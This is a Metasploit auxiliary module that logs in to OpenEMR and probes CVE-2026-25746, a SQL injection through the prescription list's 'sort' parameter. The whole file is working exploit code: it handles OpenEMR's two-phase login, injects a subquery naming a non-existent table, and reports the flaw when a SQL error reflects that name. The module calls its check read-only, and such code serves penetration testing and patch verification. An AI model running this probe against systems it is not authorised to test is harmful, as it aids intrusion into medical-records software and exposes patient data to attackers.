##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Authenticated SQL Injection in Prescription List sort',
        'Description' => %q{
          Authenticated SQL injection (CWE-89) in OpenEMR prior to 8.0.0.
          C_Prescription::list_action (Prescription::prescriptions_factory) concatenates
          the GET 'sort' parameter into an ORDER BY clause without sanitization, reachable
          at /controller.php?prescription=&list=&id=<pid>&sort=<inj>. An authenticated user
          with the patients/rx ACL can inject SQL (error/boolean/time based). This module
          confirms the vulnerability read-only via a reflected SQL error referencing an
          injected non-existent table name.
        },
        'Author' => [
          'ChrisSub08', # original PoC author
          'Rezwanul Haque',
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25746']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR installation', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('PID', [true, 'Patient ID to target for the prescription list', 1])
      ]
    )
  end

  # Injected non-existent table name whose reflection in a SQL error proves injection.
  MARKER = 'amndr_no_such_tbl_x7'.freeze

  def login
    # Phase 1: seed the PHP session by hitting the login screen.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless res
      print_error('No response seeding the login session')
      return nil
    end

    cookies = res.get_cookies

    # Phase 2: submit credentials.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to the login request')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP #{res.code} from the login request")
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location =~ /login_screen\.php/ || body =~ /login_screen\.php/ || body =~ /error=1/
      print_error('Authentication failed (redirected back to the login screen)')
      return nil
    end

    # Session id rotates after a successful login.
    fresh = res.get_cookies
    cookies = fresh unless fresh.to_s.empty?

    # Two-phase login (OpenEMR 7.0.3+): the session is not authenticated until the
    # main.php?token_main=... redirect target is actually fetched.
    unless location.include?('token_main')
      print_error('Login did not return the expected main.php?token_main redirect')
      return nil
    end

    final = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main.php'),
      'cookie' => cookies,
      'vars_get' => {
        'token_main' => location[/token_main=([^&]+)/, 1].to_s,
        'site' => datastore['SITE']
      }
    )

    if final
      refreshed = final.get_cookies
      cookies = refreshed unless refreshed.to_s.empty?
    end

    cookies
  end

  def run
    cookies = login
    unless cookies
      print_error('Unable to authenticate to OpenEMR; aborting')
      return
    end

    print_status('Authenticated; sending SQL injection probe via the prescription list sort parameter')

    injection = "(SELECT 1 FROM #{MARKER})"

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'controller.php'),
      'cookie' => cookies,
      'vars_get' => {
        'prescription' => '',
        'list' => '',
        'id' => datastore['PID'].to_s,
        'sort' => injection,
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response to the injection probe')
      return
    end

    body = res.body.to_s

    if body =~ /Site ID is missing/i
      print_error("Site ID is missing from session data (check SITE => '#{datastore['SITE']}')")
      return
    end

    if body =~ /login_screen\.php/i || body =~ /session timeout/i || body =~ /authentication/i
      print_error('Request bounced to the login/session-timeout page; session was not authenticated')
      return
    end

    unless body.include?('SQL Statement failed') && body.include?(MARKER)
      print_error('No reflected SQL error referencing the injected marker; target does not appear vulnerable')
      return
    end

    print_good("Confirmed SQL injection: server reflected a SQL error referencing injected table '#{MARKER}'")

    snippet = body[/.{0,120}#{Regexp.escape(MARKER)}.{0,120}/m].to_s.strip
    print_good("Evidence: #{snippet}") unless snippet.empty?

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Prescription List sort SQL Injection (CVE-2026-25746)',
      info: "Reflected SQL error referencing injected marker '#{MARKER}' via controller.php sort parameter",
      refs: references
    )
  end
end